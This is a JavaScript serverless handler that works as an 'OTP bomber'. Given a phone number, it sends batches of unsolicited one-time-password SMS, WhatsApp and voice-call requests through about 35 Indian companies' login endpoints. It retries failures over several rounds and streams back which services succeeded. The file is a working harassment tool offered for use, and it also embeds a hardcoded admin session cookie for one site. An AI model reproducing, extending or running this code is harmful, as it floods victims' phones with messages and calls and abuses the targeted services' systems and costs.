const T = 8000;
const UA = "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.101 Mobile Safari/537.36";
const UO = "Mozilla/5.0 (Linux; U; Android 8.1.0; en-us; CPH1909 Build/O11019) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/53.0.2785.134 Mobile Safari/537.36 OppoBrowser/2.2.5";

const CORS = {
  "Access-Control-Allow-Origin": "*",
  "Access-Control-Allow-Methods": "GET, POST, OPTIONS",
  "Access-Control-Allow-Headers": "Content-Type",
};

const BATCH_SIZE = 10;
const BATCH_DELAY_MS = 10;

function targets(num) {
  const n = num.replace(/^(?:\+?91)/, "");
  const J = (o) => JSON.stringify(o);
  const F = { "Content-Type": "application/json" };
  const a = (name, type, url, method, headers, body) => ({ name, type, url, method, headers, body });

  return [
    // ---- SMS / Call ----
    a("Amazon Voice Call","Call","https://www.amazon.in/ap/signin","POST",{"Content-Type":"application/x-www-form-urlencoded"},`phone=${n}&action=voice_otp`),
    a("CallBomberZ","Call",`https://callbomberz.online/api.php?mobile=${n}`,"GET",{}),

    // ---- WhatsApp ----
    a("KPN WhatsApp","WhatsApp","https://api.kpnfresh.com/s/authn/api/v1/otp-generate?channel=AND&version=3.2.6","POST",{"x-app-id":"66ef3594-1e51-4e15-87c5-05fc8208a20f","content-type":"application/json; charset=UTF-8"},J({"notification_channel":"WHATSAPP","phone_number":{"country_code":"+91","number":n}})),
    a("Foxy WhatsApp","WhatsApp","https://www.foxy.in/api/v2/users/send_otp","POST",F,J({"user":{"phone_number":`+91${n}`},"via":"whatsapp"})),
    a("Stratzy WhatsApp","WhatsApp","https://stratzy.in/api/web/whatsapp/sendOTP","POST",F,J({"phoneNo":n})),
    a("Jockey WhatsApp","WhatsApp",`https://www.jockey.in/apps/jotp/api/login/resend-otp/+91${n}?whatsapp=true`,"GET",{}),
    a("Rappi WhatsApp","WhatsApp","https://services.mxgrability.rappi.com/api/rappi-authentication/login/whatsapp/create","POST",F,J({"country_code":"+91","phone":n})),
    a("Eka Care WhatsApp","WhatsApp","https://auth.eka.care/auth/init","POST",{"Content-Type":"application/json","Client-Id":"androidp"},J({"payload":{"allowWhatsapp":true,"mobile":`+91${n}`},"type":"mobile"})),

    // ---- SMS ----
    a("Mystore","SMS","https://www.mystore.in/api/1/entity/ms.users/_/sendOtp?new_otp_flow=1","PUT",{"accept":"application/json, text/plain, */*","accept-language":"en-US,en;q=0.9","content-type":"application/json","cookie":"admin_token=s%3AUuSDjqOpXlW9-td7LcMQ2WzEtJXUzyX5.CWnFt7ppApwQKQjWBUqVfKKCeUIjC8NNSbFWrKhsk3E","origin":"https://www.mystore.in","referer":"https://www.mystore.in/dashboard/","user-agent":"Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36"},J({"data":{"phone":`+91${n}`}})),
    a("Rs9-in","SMS","https://rs9-in.rs9uniors.com/services/user/auth/v1/sendCode","POST",{"accept":"application/json, text/plain, */*","accept-language":"en-US,en;q=0.9","content-type":"application/json"},J({"account":n,"deviceId":"7fa715d3f1e539ab3003071c1e5c089c","loginType":1,"phoneCountryCode":"+91","cfToken":""})),
    a("Jio","SMS","https://www.jio.com/api/jio-login-service/login/sendOtp","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json","origin":"https://www.jio.com","referer":"https://www.jio.com/selfcare/login/","user-agent":"Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36"},J({"mobileNumber":n,"loginFlowType":"MOBILE","alternateNumber":""})),
    a("Delhivery","SMS",`https://dlv-api.delhivery.com/v4/otp/generate/${n}`,"GET",{"accept":"application/json, text/plain, */*","accept-language":"en-US,en;q=0.9","origin":"https://www.delhivery.com","referer":"https://www.delhivery.com/","user-agent":"Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36"}),
    a("Nobroker","SMS","https://www.nobroker.in/api/v3/account/otp/send?isOTPMandatory=true","POST",{"accept":"application/json, text/plain, */*","accept-language":"en-US,en;q=0.9","content-type":"application/x-www-form-urlencoded"},`phone=${n}&countryCode=IN`),
    a("Housing","SMS","https://mightyzeus-mum.housing.com/api/gql?apiName=LOGIN_SEND_OTP_API&emittedFrom=client_buy_home&isBot=false&platform=mobile&source=mobile&source_name=AudienceWeb","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json; charset=UTF-8","origin":"https://housing.com","referer":"https://housing.com/","user-agent":"Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36"},J({"query":"\n  mutation(\n    $email: String\n    $phone: String\n    $otpLength: Int\n    $userAgent: String\n    $method: String\n    $preference: String\n    $channel: String\n    $country: String\n  ) {\n    sendOtp(\n      phone: $phone\n      email: $email\n      otpLength: $otpLength\n      userAgent: $userAgent\n      method: $method\n      preference: $preference\n      channel: $channel\n      country: $country\n    ) {\n      success\n      message\n    }\n  }\n","variables":{"phone":n,"userAgent":"Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36","country":"in","otpLength":4,"preference":"sms"}})),
    a("Marutisuzuki","SMS","https://www.marutisuzuki.com/app-service/api/v1/authenticate/send/otp","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json","origin":"https://www.marutisuzuki.com","referer":"https://www.marutisuzuki.com/subscribe/myaccount","user-agent":"Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36"},J({"mobile":n})),
    a("App","SMS","https://app.redcliffelabs.com/api/v1/notification/send_otp/?from=website&is_resend=true","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json"},J({"phone_number":n,"short":true,"country_code":"+91","medium":""})),
    a("Hungama","SMS","https://chcommunication.api.hungama.com/v1/communication/otp","POST",{"accept":"application/json, text/plain, */*","accept-language":"en-US,en;q=0.9","content-type":"application/json","origin":"https://www.hungama.com","referer":"https://www.hungama.com/","user-agent":"Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36"},J({"mobileNo":n,"countryCode":"+91","appCode":"un","messageId":"1","emailId":"","subject":"Register","priority":"1","device":"web","variant":"v1","templateCode":1})),
    a("Visitapp","SMS","https://api.getvisitapp.com/v3/new-auth/login-phone","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json"},J({"phone":n,"countryCode":91,"platform":"WEB","ssoInfo":null,"storedUTMParams":{"utmSource":"","utmCampaign":"Web LP - labs"},"emailCode":"","evId":""})),
    a("Refyne","SMS","https://prod-api.refyne.co.in/auth/v3/send-otp","POST",{"accept":"application/json, text/plain, */*","accept-language":"en-US,en;q=0.9","content-type":"application/json"},J({"channel":"SMS","recipient":n})),
    a("CreditSea","SMS","https://backend.creditsea.com/api/v1/otp/generate-otp","POST",{"accept":"application/json, text/plain, */*","accept-language":"en-US,en;q=0.9","content-type":"application/json","platform":"CREDITSEA"},J({"fName":null,"lName":null,"phoneNumber":n,"isWebUser":true})),
    a("IGP","SMS","https://www.igp.com/v2/loginSignup","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json; charset=UTF-8","x-requested-with":"XMLHttpRequest"},J({"email":"","mprefix":"91","mob":n,"cid":"99","claimNumber":false,"newUserFlag":false,"verifyOtp":false,"otp":"","isGuest":false,"isInternational":false})),
    a("Physicswallah","SMS","https://physicswallah.studybeepro.in/api/auth/login","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json"},J({"phoneNumber":n,"smsType":"0","fallback":"false"})),
    a("Vidyagram","SMS",`https://vidyagram.studybeepro.site/auth.php?action=send_otp&mobile=${n}`,"GET",{"accept":"*/*","accept-language":"en-US,en;q=0.9"}),

    // ---- StudyPanda ----
    a("Studypanda Sarrthiias SMS","SMS","https://studypanda.live/api/sarrthiias/auth","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json"},J({"action":"register","mobile":n,"firstName":"Lund","smsType":1,"randomId":"901312c0-259a-44f8-ae6d-8ef005e3b610"})),
    a("Studypanda Sarrthiias WA","WhatsApp","https://studypanda.live/api/sarrthiias/auth","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json"},J({"action":"register","mobile":n,"firstName":"Lund","smsType":0,"randomId":"901312c0-259a-44f8-ae6d-8ef005e3b610"})),
    a("Studypanda Vidyakul","SMS","https://studypanda.live/api/vidyakul/auth","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json"},J({"action":"send_otp","mobile":n})),
    a("Studypanda Tarungrover","SMS","https://studypanda.live/api/tarungrover/auth","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json"},J({"action":"send_otp","mode":"phone","mobile":n,"email":""})),
    a("Studypanda RWA","SMS",`https://studypanda.live/api/rwa/get/sendotp?phone=${n}&device_id=59ecd5fb-b744-4efd-bfb7-e35d4a375871`,"GET",{}),
    a("StudyPanda SMS","SMS","https://studypanda.live/api/nt-auth","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json","device_id":"jituxpanda_access_1d25dd8b01ed471e8269a3299dd72d6emwqgrm4g"},J({"action":"check_user","mobile":n,"device_id":"jituxpanda_access_1d25dd8b01ed471e8269a3299dd72d6emwqgrm4g","is_sms":"1","app_id":"1772100600"})),
    a("StudyPanda WA","WhatsApp","https://studypanda.live/api/nt-auth","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json","device_id":"jituxpanda_access_1d25dd8b01ed471e8269a3299dd72d6emwqgrm4g"},J({"action":"check_user","mobile":n,"device_id":"jituxpanda_access_1d25dd8b01ed471e8269a3299dd72d6emwqgrm4g","is_sms":"2","app_id":"1772100600"})),
    a("StudyPanda SMS Old","SMS","https://studypanda.live/api/nt-auth","POST",F,J({action:"check_user",mobile:n,device_id:"jituxpanda_access_84b6e11126404350b2943e69d91b1427mx0c2pi0",is_sms:"1"})),
    a("StudyPanda WA Old","WhatsApp","https://studypanda.live/api/nt-auth","POST",F,J({action:"check_user",mobile:n,device_id:"jituxpanda_access_84b6e11126404350b2943e69d91b1427mx0c2pi0",is_sms:"2"})),
    a("StudyPanda SciFun","SMS",`https://studypanda.live/api/scienceandfun/login?phone=${n}`,"GET",{}),
    a("StudyPanda Vibrant","SMS",`https://studypanda.live/api/vibrant/login?phone=${n}`,"GET",{}),
    a("Classplus","SMS","https://api.classplusapp.com/cams/uploader/otp/generate","POST",F,J({mobile:n,countryCode:"91",orgCode:"classplus"}))
  ];
}

function splitUrl(fullUrl) {
  try {
    const u = new URL(fullUrl);
    return { base: `${u.protocol}//${u.host}`, endpoint: u.pathname + (u.search || "") };
  } catch {
    return { base: fullUrl, endpoint: "" };
  }
}

function analyzeResponse(status, txt, ct) {
  const body = (txt || "").trim();
  const low = body.toLowerCase();

  if (status < 200 || status >= 300) {
    return { ok: false, reason: `HTTP ${status}` };
  }
  if (!body) {
    return { ok: false, reason: "Empty body (2xx)" };
  }
  if ((ct || "").includes("text/html") && !/otp|success/i.test(low)) {
    return { ok: false, reason: "HTML page (not API)" };
  }
  if (/"success"\s*:\s*false/i.test(body) || /"status"\s*:\s*false/i.test(body) || /"ok"\s*:\s*false/i.test(body)) {
    return { ok: false, reason: "Soft fail (success:false)" };
  }
  if (/"(error|err|message)"\s*:\s*"/i.test(body) && /invalid|not valid|failed|error|denied|expired|missing|required/i.test(low)) {
    return { ok: false, reason: "Soft fail (error message)" };
  }
  if (/^(invalid|error|failed|unauthorized|forbidden)/i.test(body)) {
    return { ok: false, reason: "Soft fail (" + body.slice(0, 40) + ")" };
  }
  return { ok: true };
}

async function call(cfg) {
  const t0 = Date.now();
  const opts = { method: cfg.method || "GET", headers: cfg.headers || {}, signal: AbortSignal.timeout(T) };
  if (cfg.body !== undefined && cfg.method !== "GET" && cfg.method !== "HEAD") opts.body = cfg.body;
  const r = await fetch(cfg.url, opts);
  const ms = Date.now() - t0;
  const txt = await r.text();
  const ct = r.headers.get("content-type") || "";
  const verdict = analyzeResponse(r.status, txt, ct);

  if (!verdict.ok) {
    const e = new Error(verdict.reason);
    e.httpStatus = r.status;
    e.durationMs = ms;
    e.responseBody = txt.slice(0, 2000);
    throw e;
  }

  return {
    httpStatus: r.status,
    durationMs: ms,
    responseBody: txt.slice(0, 2000),
  };
}

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

export const onRequest = async ({ request }) => {
  if (request.method === "OPTIONS") return new Response(null, { status: 204, headers: CORS });

  const url = new URL(request.url);
  const raw = (url.searchParams.get("num") || url.searchParams.get("phone") || "").trim();
  if (!raw) return new Response("Missing ?num=<number>", { status: 400, headers: CORS });
  const num = raw.replace(/[\s()-]/g, "");
  if (!/^\+?\d{7,15}$/.test(num)) return new Response("Invalid phone number", { status: 400, headers: CORS });

  let delay = parseInt(url.searchParams.get("delay") || String(BATCH_DELAY_MS), 10);
  if (!Number.isFinite(delay) || delay < 0) delay = BATCH_DELAY_MS;
  if (delay > 5000) delay = 5000;

  let rounds = parseInt(url.searchParams.get("rounds") || "1", 10);
  if (!Number.isFinite(rounds) || rounds < 1) rounds = 1;
  if (rounds > 10) rounds = 10;

  const allApis = targets(num);
  const encoder = new TextEncoder();
  const t0 = Date.now();

  const stream = new ReadableStream({
    async start(controller) {
      const send = (obj) => controller.enqueue(encoder.encode(`data: ${JSON.stringify(obj)}\n\n`));

      send({ event: "start", total: allApis.length, delay, rounds });

      const succeeded = new Map();
      const failedFinal = [];
      let pending = allApis.slice();

      for (let round = 1; round <= rounds && pending.length > 0; round++) {
        send({ event: "round_start", round, total: rounds, attemptCount: pending.length });
        const stillFailing = [];

        for (let i = 0; i < pending.length; i += BATCH_SIZE) {
          const batch = pending.slice(i, i + BATCH_SIZE);

          batch.forEach((cfg, j) => {
            send({
              event: "request_start",
              round,
              index: i + j + 1,
              total: pending.length,
              api: cfg.name,
            });
          });

          const settled = await Promise.allSettled(batch.map(call));

          settled.forEach((o, j) => {
            const cfg = batch[j];
            const { base, endpoint } = splitUrl(cfg.url);

            if (o.status === "fulfilled") {
              const entry = {
                api: cfg.name, type: cfg.type, method: cfg.method,
                base, endpoint, url: cfg.url,
                httpStatus: o.value.httpStatus,
                durationMs: o.value.durationMs,
                response: o.value.responseBody,
                round,
              };
              if (!succeeded.has(cfg.name + "|" + cfg.url)) {
                succeeded.set(cfg.name + "|" + cfg.url, entry);
              }
              send({ event: "result", status: "success", ...entry });
            } else {
              const r = o.reason;
              const isT = r?.name === "TimeoutError" || r?.name === "AbortError";
              stillFailing.push(cfg);
              send({
                event: "result", status: "failed",
                api: cfg.name, type: cfg.type, method: cfg.method,
                base, endpoint, url: cfg.url,
                httpStatus: r?.httpStatus ?? null,
                error: isT ? `Timeout ${T}ms` : (r?.message || "Unknown"),
                response: r?.responseBody || "",
                round,
              });
            }
          });

          const isLastBatch = i + BATCH_SIZE >= pending.length;
          const isLastRound = round === rounds;
          if (delay > 0 && !(isLastBatch && isLastRound)) {
            send({ event: "gap", ms: delay, round });
            await sleep(delay);
          }
        }

        pending = stillFailing;
        send({ event: "round_done", round, remaining: pending.length });
      }

      for (const cfg of pending) {
        const { base, endpoint } = splitUrl(cfg.url);
        failedFinal.push({
          api: cfg.name, type: cfg.type, method: cfg.method,
          base, endpoint, url: cfg.url,
        });
      }

      send({
        event: "done",
        summary: {
          total: allApis.length,
          fulfilled: succeeded.size,
          rejected: failedFinal.length,
          rounds, delay,
          totalDurationMs: Date.now() - t0,
        },
        succeededApis: Array.from(succeeded.values()),
        failedApis: failedFinal,
      });

      controller.close();
    },
  });

  return new Response(stream, {
    headers: {
      "Content-Type": "text/event-stream",
      "Cache-Control": "no-cache",
      "Connection": "keep-alive",
      ...CORS,
    },
  });
};
